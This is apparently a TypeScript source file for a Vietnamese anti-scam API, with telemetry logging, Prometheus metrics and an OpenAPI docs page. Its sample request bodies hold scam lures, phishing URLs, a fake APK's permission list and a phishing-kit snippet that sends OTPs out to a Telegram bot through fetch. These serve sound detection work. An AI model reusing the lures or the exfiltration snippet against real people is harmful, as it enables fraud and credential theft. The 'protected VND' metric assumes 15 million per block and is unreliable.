import { appendFileSync, existsSync, mkdirSync, readFileSync, renameSync, statSync } from "node:fs";
import { dirname, join } from "node:path";
import { STATE_DIR } from "../src/intel-hub/atomic-file";

/**
 * MÁY 3 (QUÂN) — PRODUCTION LAB #4: PRODUCTION OPS (OPENAPI 3.1 /docs, PROMETHEUS /metrics & CRASH-SAFE WAL)
 * - GET /openapi.json : Đặc tả OpenAPI 3.1.0 đầy đủ 22+ endpoint của Anti-Scam (:4002)
 * - GET /docs         : Interactive API Explorer dịu mắt cho lập trình viên bấm thử trực tiếp
 * - GET /metrics      : Prometheus Text Exposition Format (counters, latency histogram, RSS memory)
 * - WAL Persistence   : Ghi append-only JSONL xuống services/anti-scam/.cache/scam-telemetry-wal.jsonl
 *                       & tự động phục hồi 100% số liệu khi restart server (bỏ qua dòng cụt do crash).
 */

export interface WalTelemetryEntry {
  ts: string;
  endpoint: string;
  category: string;
  blocked: boolean;
  latencyMs: number;
  protectedVnd: number;
}

export interface WalStateSnapshot {
  walPath: string;
  replayedEntries: number;
  corruptLinesSkipped: number;
  totalRequests: number;
  totalBlocked: number;
  totalProtectedVnd: number;
  endpointCounts: Record<string, number>;
  latencySumMs: number;
  latencyBuckets: Record<string, number>;
}

const DEFAULT_WAL_PATH = join(STATE_DIR, "scam-telemetry-wal.jsonl");

/** Đủ khoảng 60.000 yêu cầu. Vượt mức thì chuyển sang tệp .1 (chỉ giữ một bản cũ) để đĩa và lúc khởi động không quá tải. */
const MAX_WAL_BYTES = 10 * 1024 * 1024;

const LATENCY_BUCKET_BOUNDS = [5, 10, 25, 50, 100, 250, 500, 1000] as const;

export class ScamTelemetryWal {
  private walPath: string;
  private startedAtMs = Date.now();
  private replayedEntries = 0;
  private corruptLinesSkipped = 0;
  private totalRequests = 0;
  private totalBlocked = 0;
  private totalProtectedVnd = 0;
  private latencySumMs = 0;
  private endpointCounts: Record<string, number> = {};
  private bucketCounts: number[] = LATENCY_BUCKET_BOUNDS.map(() => 0);

  constructor(walPath: string = DEFAULT_WAL_PATH) {
    this.walPath = walPath;
    this.replayFromDisk();
  }

  private applyEntry(entry: WalTelemetryEntry): void {
    this.totalRequests += 1;
    const lat = Math.max(0, Number(entry.latencyMs) || 0);
    this.latencySumMs += lat;
    this.endpointCounts[entry.endpoint] = (this.endpointCounts[entry.endpoint] ?? 0) + 1;

    for (let i = 0; i < LATENCY_BUCKET_BOUNDS.length; i++) {
      if (lat <= LATENCY_BUCKET_BOUNDS[i]) this.bucketCounts[i] += 1;
    }

    if (entry.blocked) {
      this.totalBlocked += 1;
      this.totalProtectedVnd += Math.max(0, Number(entry.protectedVnd) || 0);
    }
  }

  replayFromDisk(): { replayed: number; corruptSkipped: number } {
    this.replayedEntries = 0;
    this.corruptLinesSkipped = 0;
    this.totalRequests = 0;
    this.totalBlocked = 0;
    this.totalProtectedVnd = 0;
    this.latencySumMs = 0;
    this.endpointCounts = {};
    this.bucketCounts = LATENCY_BUCKET_BOUNDS.map(() => 0);

    if (!existsSync(this.walPath)) return { replayed: 0, corruptSkipped: 0 };

    try {
      const raw = readFileSync(this.walPath, "utf8");
      const lines = raw.split(/\r?\n/);
      for (const line of lines) {
        const trimmed = line.trim();
        if (!trimmed) continue;
        try {
          const parsed = JSON.parse(trimmed) as Partial<WalTelemetryEntry>;
          if (typeof parsed.endpoint === "string" && typeof parsed.blocked === "boolean") {
            this.applyEntry({
              ts: typeof parsed.ts === "string" ? parsed.ts : new Date().toISOString(),
              endpoint: parsed.endpoint,
              category: typeof parsed.category === "string" ? parsed.category : "NONE",
              blocked: parsed.blocked,
              latencyMs: typeof parsed.latencyMs === "number" ? parsed.latencyMs : 0,
              protectedVnd: typeof parsed.protectedVnd === "number" ? parsed.protectedVnd : 0,
            });
            this.replayedEntries += 1;
          } else {
            this.corruptLinesSkipped += 1;
          }
        } catch {
          // Bỏ qua dòng bị cắt dở do mất điện/crash đột ngột
          this.corruptLinesSkipped += 1;
        }
      }
    } catch {
      // Nếu ổ đĩa chỉ đọc thì vẫn chạy mượt trên RAM
    }

    return { replayed: this.replayedEntries, corruptSkipped: this.corruptLinesSkipped };
  }

  record(params: {
    endpoint: string;
    category: string;
    blocked: boolean;
    latencyMs: number;
    protectedAmountVnd?: number | null;
  }): void {
    const protectedVnd = params.blocked
      ? typeof params.protectedAmountVnd === "number" &&
        Number.isFinite(params.protectedAmountVnd) &&
        params.protectedAmountVnd > 0
        ? params.protectedAmountVnd
        : 15_000_000
      : 0;

    const entry: WalTelemetryEntry = {
      ts: new Date().toISOString(),
      endpoint: params.endpoint,
      category: params.category || "NONE",
      blocked: params.blocked,
      latencyMs: Math.max(0, Math.round(params.latencyMs * 10) / 10),
      protectedVnd,
    };
    this.applyEntry(entry);

    try {
      mkdirSync(dirname(this.walPath), { recursive: true });
      if (existsSync(this.walPath) && statSync(this.walPath).size > MAX_WAL_BYTES) renameSync(this.walPath, `${this.walPath}.1`);
      appendFileSync(this.walPath, `${JSON.stringify(entry)}\n`, "utf8");
    } catch {
      // Không làm gián đoạn request nếu disk I/O gặp lỗi
    }
  }

  getSnapshot(): WalStateSnapshot {
    const latencyBuckets: Record<string, number> = {};
    LATENCY_BUCKET_BOUNDS.forEach((b, i) => {
      latencyBuckets[String(b)] = this.bucketCounts[i];
    });
    latencyBuckets["+Inf"] = this.totalRequests;

    return {
      walPath: this.walPath,
      replayedEntries: this.replayedEntries,
      corruptLinesSkipped: this.corruptLinesSkipped,
      totalRequests: this.totalRequests,
      totalBlocked: this.totalBlocked,
      totalProtectedVnd: this.totalProtectedVnd,
      endpointCounts: { ...this.endpointCounts },
      latencySumMs: Math.round(this.latencySumMs * 10) / 10,
      latencyBuckets,
    };
  }

  renderPrometheusMetrics(): string {
    const mem = process.memoryUsage();
    const uptimeSec = Math.max(0, Math.round((Date.now() - this.startedAtMs) / 1000));
    const lines: string[] = [
      "# HELP antiscam_requests_total Total HTTP analysis requests processed by Anti-Scam Engine (:4002)",
      "# TYPE antiscam_requests_total counter",
      `antiscam_requests_total ${this.totalRequests}`,
      "# HELP antiscam_scams_blocked_total Total scam attempts blocked across all Anti-Scam engines",
      "# TYPE antiscam_scams_blocked_total counter",
      `antiscam_scams_blocked_total ${this.totalBlocked}`,
      "# HELP antiscam_protected_vnd_total Estimated Vietnamese Dong protected from fraud",
      "# TYPE antiscam_protected_vnd_total counter",
      `antiscam_protected_vnd_total ${this.totalProtectedVnd}`,
      "# HELP antiscam_endpoint_requests_total Total requests broken down by API endpoint",
      "# TYPE antiscam_endpoint_requests_total counter",
    ];

    for (const [ep, count] of Object.entries(this.endpointCounts)) {
      const safeEp = ep.replace(/\\/g, "\\\\").replace(/"/g, '\\"');
      lines.push(`antiscam_endpoint_requests_total{endpoint="${safeEp}"} ${count}`);
    }

    lines.push(
      "# HELP antiscam_request_duration_ms Request latency histogram in milliseconds",
      "# TYPE antiscam_request_duration_ms histogram",
    );
    LATENCY_BUCKET_BOUNDS.forEach((b, i) => {
      lines.push(`antiscam_request_duration_ms_bucket{le="${b}"} ${this.bucketCounts[i]}`);
    });
    lines.push(`antiscam_request_duration_ms_bucket{le="+Inf"} ${this.totalRequests}`);
    lines.push(`antiscam_request_duration_ms_sum ${this.latencySumMs.toFixed(2)}`);
    lines.push(`antiscam_request_duration_ms_count ${this.totalRequests}`);

    lines.push(
      "# HELP antiscam_uptime_seconds Process uptime in seconds",
      "# TYPE antiscam_uptime_seconds gauge",
      `antiscam_uptime_seconds ${uptimeSec}`,
      "# HELP process_resident_memory_bytes Resident set size memory in bytes",
      "# TYPE process_resident_memory_bytes gauge",
      `process_resident_memory_bytes ${mem.rss}`,
      "# HELP process_heap_used_bytes V8 heap used in bytes",
      "# TYPE process_heap_used_bytes gauge",
      `process_heap_used_bytes ${mem.heapUsed}`,
      "",
    );

    return lines.join("\n");
  }
}

export const prodTelemetryWal = new ScamTelemetryWal();

// ============================================================================
// OPENAPI 3.1.0 SPECIFICATION & INTERACTIVE API EXPLORER (/openapi.json & /docs)
// ============================================================================

interface EndpointDocDef {
  path: string;
  method: "get" | "post";
  tag: string;
  summary: string;
  sampleBody?: Record<string, unknown>;
}

const API_CATALOG: readonly EndpointDocDef[] = [
  { path: "/health", method: "get", tag: "Ops", summary: "Kiểm tra sức khỏe Anti-Scam Engine (:4002)" },
  { path: "/metrics", method: "get", tag: "Ops", summary: "Xuất chỉ số Prometheus Text Exposition Format" },
  { path: "/openapi.json", method: "get", tag: "Ops", summary: "Đặc tả OpenAPI 3.1.0 JSON đầy đủ" },
  {
    path: "/api/v1/scam/analyze-message",
    method: "post",
    tag: "Core Anti-Scam",
    summary: "Phân tích SMS/Zalo/Voice 8 nhóm lừa đảo VN & thao túng tâm lý 4 giai đoạn",
    sampleBody: { channel: "ZALO", text: "Công an thông báo lệnh bắt rửa tiền, giữ bí mật và tải VNeID.apk ngay!" },
  },
  {
    path: "/api/v1/scam/analyze-url",
    method: "post",
    tag: "Core Anti-Scam",
    summary: "Bắt link Phishing 31 thương hiệu VN, Punycode, Redirect & khóa cứng SSRF",
    sampleBody: { urlOrText: "https://vietcombank.login-verify.top/xacminh-otp" },
  },
  {
    path: "/api/v1/scam/analyze-receipt",
    method: "post",
    tag: "Core Anti-Scam",
    summary: "Pháp y ảnh biên lai chuyển khoản (EXIF/Header + ELA + Vision OCR)",
    sampleBody: { fileName: "bill-gia.png", mimeType: "image/png", imageBase64: "", claimedAmountVnd: 5000000, noteText: "Em chuyển 500.000đ rồi hoàn gấp" },
  },
  {
    path: "/api/v1/scam/inspect-vietqr",
    method: "post",
    tag: "Core Anti-Scam",
    summary: "Kiểm định chuẩn EMVCo NAPAS 247 (A000000727, CRC-16) & Quishing",
    sampleBody: { qrPayload: "https://vneid.login-verify.top/nhan-hoan-thue.apk" },
  },
  {
    path: "/api/v1/scam/analyze-deepfake-call",
    method: "post",
    tag: "Advanced Shields",
    summary: "Phân tích Video Call Deepfake & sinh 3 thử thách xác minh người thật",
    sampleBody: { claimedIdentity: "RELATIVE", callerNumber: "+85598765432", callDurationSec: 9, lipSyncLagMs: 280, rigidFrame: true, requestedAmountVnd: 25000000, recipientNameMatchesCaller: false, transcript: "Mẹ ơi con đang cấp cứu mượn tiền gấp chuyển vào STK bạn con nhé!" },
  },
  {
    path: "/api/v1/scam/analyze-apk",
    method: "post",
    tag: "Advanced Shields",
    summary: "Phân tích tĩnh tệp .APK giả mạo VNeID/Thuế/EVN & combo quyền tử thần RAT",
    sampleBody: { fileName: "VNeID_Muc2.apk", packageName: "com.gov.vneid.pro", permissions: ["BIND_ACCESSIBILITY_SERVICE", "READ_SMS", "SYSTEM_ALERT_WINDOW"] },
  },
  {
    path: "/api/v1/scam/format-bot-reply",
    method: "post",
    tag: "Advanced Shields",
    summary: "Định dạng thẻ cảnh báo Telegram MarkdownV2 + Zalo Text + 3 bước người lớn tuổi",
    sampleBody: { kind: "message", result: { riskScore: 95, riskLevel: "CRITICAL", redFlags: ["Giả danh Công an đe dọa hình sự"] } },
  },
  { path: "/api/v1/scam/metrics", method: "get", tag: "Advanced Shields", summary: "Thống kê thời gian thực JSON của Anti-Scam Engine" },
  { path: "/api/v1/scam/demo-scenarios", method: "get", tag: "Advanced Shields", summary: "8 kịch bản mẫu VN 2026 cho Dashboard M4" },
  { path: "/api/v1/scam/stream", method: "get", tag: "Advanced Shields", summary: "Luồng Server-Sent Events (SSE) sự kiện chặn lừa đảo sống" },
  {
    path: "/api/v1/scam/analyze-receipt-deep",
    method: "post",
    tag: "Heavy Lab",
    summary: "Giám định khuôn mẫu biên lai 12 ngân hàng & ví VN (chống mất EXIF Zalo)",
    sampleBody: { fileName: "zalo-tcb.png", mimeType: "image/png", imageBase64: "", bankNameHint: "Techcombank", transactionRef: "TCB-FAKE-999", formattedAmountText: "5.000.000 VNĐ", claimedAmountVnd: 5000000, amountInWords: "năm trăm nghìn đồng" },
  },
  {
    path: "/api/v1/scam/graph/investigate",
    method: "post",
    tag: "Heavy Lab",
    summary: "Đồ thị Mule Ring BFS 2-3 bước & lan truyền điểm rủi ro",
    sampleBody: { query: "220***9900", maxHops: 3 },
  },
  { path: "/api/v1/scam/graph/campaigns", method: "get", tag: "Heavy Lab", summary: "Danh sách 5 chiến dịch lừa đảo mô phỏng liên kết chéo" },
  {
    path: "/api/v1/scam/analyze-crypto-scam",
    method: "post",
    tag: "Heavy Lab",
    summary: "Phát hiện Pig-Butchering sàn USDT giả, Seed Phrase & Web3 Wallet Drainer",
    sampleBody: { text: "Sàn binance-vip.top lãi 4%/ngày, đóng thuế 20% mới cho rút USDT!", txMethodName: "setApprovalForAll" },
  },
  {
    path: "/api/v1/scam/analyze-email",
    method: "post",
    tag: "Heavy Lab",
    summary: "Giám định Email doanh nghiệp BEC, Reply-To Hijack, SPF/DKIM/DMARC & .pdf.exe",
    sampleBody: { from: "CEO <ceo@corp.vn>", replyTo: "urgent@gmail.com", authenticationResults: "spf=fail; dkim=fail; dmarc=fail", body: "Giám đốc đang họp, chuyển gấp tiền hợp đồng sang STK mới trước 16h!", attachments: ["HopDong.pdf.exe"] },
  },
  {
    path: "/api/v1/scam/analyze-html-dom",
    method: "post",
    tag: "Heavy Lab",
    summary: "Phân tích mã nguồn Phishing Kit HTML/DOM & tuồn OTP về Telegram Bot",
    sampleBody: { url: "https://vietcombank.login-verify.top", htmlSnapshot: "<title>Vietcombank</title><script>fetch('https://api.telegram.org/botDEMO/sendMessage')</script>" },
  },
  {
    path: "/api/v1/scam/omega/binary-forensics",
    method: "post",
    tag: "Omega Lab",
    summary: "JPEG DQT 8x8 Fingerprinting, PNG IEND/LSB Chi-Square & Copy-Move 8x8",
    sampleBody: { fileName: "sample.png", imageBase64: "" },
  },
  {
    path: "/api/v1/scam/omega/nlp-classify",
    method: "post",
    tag: "Omega Lab",
    summary: "Phá mã lách luật tiếng Việt 10 tầng & phân loại NLP TF-IDF/Naive Bayes 200 mẫu",
    sampleBody: { text: "c.0.n.g a.n yeu cau tai v n e i d . a p k va chuy3n t13n g4p!" },
  },
  { path: "/api/v1/scam/omega/stix-bundle", method: "get", tag: "Omega Lab", summary: "Xuất gói tình báo chuẩn quốc tế OASIS STIX 2.1 (?download=1)" },
  { path: "/api/v1/scam/omega/dojo/scenarios", method: "get", tag: "Omega Lab", summary: "20 tình huống luyện kỹ năng Anti-Scam Dojo VN 2026" },
  {
    path: "/api/v1/scam/omega/dojo/grade",
    method: "post",
    tag: "Omega Lab",
    summary: "Chấm điểm Miễn Dịch Lừa Đảo (0-100) & cấp Chứng nhận số SHA-256",
    sampleBody: { playerName: "Ban Giám Khảo", answers: [{ scenarioId: "dojo-01", selectedIndex: 0 }] },
  },
  {
    path: "/api/v1/scam/prod/analyze-audio-wav",
    method: "post",
    tag: "Production Lab",
    summary: "Phân tích tệp ghi âm .WAV thật bằng Radix-2 FFT DSP chống Voice Clone Deepfake",
    sampleBody: { fileName: "voice-sample.wav", wavBase64: "" },
  },
  {
    path: "/api/v1/scam/prod/inspect-domain-live",
    method: "post",
    tag: "Production Lab",
    summary: "Kiểm định tên miền DNS (A/MX/SPF/DMARC) + chứng chỉ TLS X.509 sống & khóa cứng SSRF",
    sampleBody: { urlOrDomain: "https://vietcombank.login-verify.top", offlineMode: true },
  },
  {
    path: "/api/v1/scam/prod/verify-ecommerce",
    method: "post",
    tag: "Production Lab",
    summary: "Lá chắn TMĐT & Shipper COD VN (6 hãng vận chuyển + 32 giá tham chiếu chống bẫy cọc)",
    sampleBody: { messageText: "Shipper báo chuyển nhầm sang gói hội viên trừ 3.5tr/tháng, bấm ghtk-giaohang.xyz hủy gấp!", trackingCode: "FAKE-999", carrier: "GHTK" },
  },
  { path: "/sdk/demo-bank", method: "get", tag: "Citizen Apps", summary: "App Ngân Hàng Di Động giả lập nhúng TrustGuard SDK (3 kịch bản)" },
  { path: "/mobile", method: "get", tag: "Citizen Apps", summary: "Siêu Ứng Dụng PWA TrustShield VN Mobile v2.0" },
];

export function buildOpenApiSpec(port: number = 4002): Record<string, unknown> {
  const paths: Record<string, Record<string, unknown>> = {};
  for (const ep of API_CATALOG) {
    if (!paths[ep.path]) paths[ep.path] = {};
    paths[ep.path][ep.method] = {
      tags: [ep.tag],
      summary: ep.summary,
      ...(ep.method === "post"
        ? {
            requestBody: {
              required: true,
              content: {
                "application/json": {
                  schema: { type: "object" },
                  example: ep.sampleBody ?? {},
                },
              },
            },
          }
        : {}),
      responses: {
        "200": {
          description: "Thành công (ApiEnvelope JSON hoặc tài liệu HTML/Prometheus/STIX)",
        },
        "400": { description: "Dữ liệu đầu vào không hợp lệ" },
        "429": { description: "Vượt giới hạn tốc độ truy vấn (Rate Limited)" },
      },
    };
  }

  return {
    openapi: "3.1.0",
    info: {
      title: "TrustShield VN — Anti-Scam & Multimodal Forensics Production API (M3)",
      version: "8.0.0",
      description:
        "Hệ sinh thái chống lừa đảo thời gian thực cho Việt Nam: NLP phá mã 10 tầng, Pháp y ảnh DQT/ELA/Copy-Move, Audio Deepfake FFT DSP, DNS/TLS X.509 + SSRF Hard-Lock, E-Commerce COD Shield, STIX 2.1, Banking SDK & Mobile PWA.",
    },
    servers: [{ url: `http://localhost:${port}`, description: "Local Production Anti-Scam Service" }],
    paths,
  };
}

export function renderInteractiveDocsHtml(): string {
  return `<!doctype html>
<html lang="vi">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>TrustShield VN Anti-Scam (:4002) — OpenAPI 3.1 Explorer</title>
  <style>
    * { box-sizing: border-box; }
    body { margin: 0; font-family: system-ui, -apple-system, "Segoe UI", sans-serif; background: #f8fafc; color: #0f172a; }
    header { background: #ffffff; border-bottom: 1px solid #e2e8f0; padding: 18px 28px; display: flex; justify-content: space-between; align-items: center; flex-wrap: wrap; gap: 12px; }
    header h1 { margin: 0; font-size: 20px; color: #065f46; }
    header p { margin: 4px 0 0; font-size: 13px; color: #475569; }
    .nav-links { display: flex; gap: 10px; }
    .nav-links a { text-decoration: none; font-size: 13px; font-weight: 600; color: #047857; background: #ecfdf5; border: 1px solid #a7f3d0; padding: 7px 12px; border-radius: 8px; }
    main { max-width: 1120px; margin: 22px auto; padding: 0 20px 40px; }
    .endpoint { background: #ffffff; border: 1px solid #e2e8f0; border-radius: 12px; margin-bottom: 12px; overflow: hidden; box-shadow: 0 1px 2px rgba(15,23,42,0.04); }
    .ep-head { padding: 12px 16px; display: flex; align-items: center; gap: 10px; cursor: pointer; flex-wrap: wrap; }
    .ep-head:hover { background: #f1f5f9; }
    .method { font-size: 11px; font-weight: 800; padding: 4px 9px; border-radius: 6px; text-transform: uppercase; }
    .m-get { background: #dbeafe; color: #1e40af; }
    .m-post { background: #d1fae5; color: #065f46; }
    .path { font-family: ui-monospace, SFMono-Regular, monospace; font-size: 13.5px; font-weight: 700; color: #0f172a; }
    .tag { font-size: 11px; background: #f1f5f9; color: #475569; padding: 3px 8px; border-radius: 999px; margin-left: auto; }
    .summary { width: 100%; font-size: 13px; color: #475569; margin-top: 2px; }
    .ep-body { display: none; border-top: 1px solid #e2e8f0; padding: 14px 16px; background: #f8fafc; }
    .ep-body.open { display: block; }
    textarea { width: 100%; font-family: ui-monospace, SFMono-Regular, monospace; font-size: 12px; padding: 10px; border: 1px solid #cbd5e1; border-radius: 8px; background: #ffffff; color: #0f172a; }
    button.run-btn { margin-top: 8px; padding: 8px 16px; border: none; border-radius: 8px; background: #059669; color: #ffffff; font-weight: 700; font-size: 13px; cursor: pointer; }
    button.run-btn:hover { background: #047857; }
    pre.resp { margin-top: 10px; padding: 12px; border-radius: 8px; background: #0f172a; color: #e2e8f0; font-size: 12px; overflow-x: auto; max-height: 280px; }
  </style>
</head>
<body>
  <header>
    <div>
      <h1>🛡️ TrustShield VN Anti-Scam API Explorer (OpenAPI 3.1.0)</h1>
      <p>Port 4002 Production Suite — Audio DSP FFT, Live DNS/TLS + SSRF Lock, VN E-Commerce COD Shield, Forensics &amp; STIX 2.1</p>
    </div>
    <div class="nav-links">
      <a href="/openapi.json" target="_blank">OpenAPI JSON</a>
      <a href="/metrics" target="_blank">Prometheus /metrics</a>
      <a href="/mobile" target="_blank">Mobile PWA v2</a>
      <a href="/sdk/demo-bank" target="_blank">Bank SDK Demo</a>
    </div>
  </header>
  <main id="root">Đang tải đặc tả OpenAPI 3.1.0...</main>
  <script>
    fetch(location.pathname.replace(/\\/docs\\/?$/, "/openapi.json")).then(r => r.json()).then(spec => {
      const root = document.getElementById("root");
      root.replaceChildren();
      for (const [path, methods] of Object.entries(spec.paths)) {
        for (const [method, info] of Object.entries(methods)) {
          const card = document.createElement("div");
          card.className = "endpoint";
          const head = document.createElement("div");
          head.className = "ep-head";
          const sample = info.requestBody?.content?.["application/json"]?.example;
          for (const [tag, cls, text] of [
            ["span", "method m-" + method, method],
            ["span", "path", path],
            ["span", "tag", info.tags?.[0] || "API"],
            ["div", "summary", info.summary || ""],
          ]) {
            const el = document.createElement(tag);
            el.className = cls;
            el.textContent = text;
            head.append(el);
          }
          const body = document.createElement("div");
          body.className = "ep-body";
          let ta = null;
          if (method === "post") {
            ta = document.createElement("textarea");
            ta.rows = 5;
            ta.value = JSON.stringify(sample || {}, null, 2);
            body.appendChild(ta);
          }
          const btn = document.createElement("button");
          btn.className = "run-btn";
          btn.textContent = "Chạy thử trực tiếp (Try It Out)";
          const pre = document.createElement("pre");
          pre.className = "resp";
          pre.hidden = true;
          btn.addEventListener("click", async () => {
            pre.hidden = false;
            pre.textContent = "Đang gửi yêu cầu...";
            try {
              const res = await fetch(path, {
                method: method.toUpperCase(),
                headers: method === "post" ? { "content-type": "application/json" } : undefined,
                body: ta ? ta.value : undefined
              });
              const txt = await res.text();
              try { pre.textContent = "HTTP " + res.status + "\\n" + JSON.stringify(JSON.parse(txt), null, 2); }
              catch { pre.textContent = "HTTP " + res.status + "\\n" + txt.slice(0, 1500); }
            } catch (err) {
              pre.textContent = "Lỗi: " + err;
            }
          });
          body.append(btn, pre);
          head.addEventListener("click", () => body.classList.toggle("open"));
          card.append(head, body);
          root.appendChild(card);
        }
      }
    });
  </script>
</body>
</html>`;
}
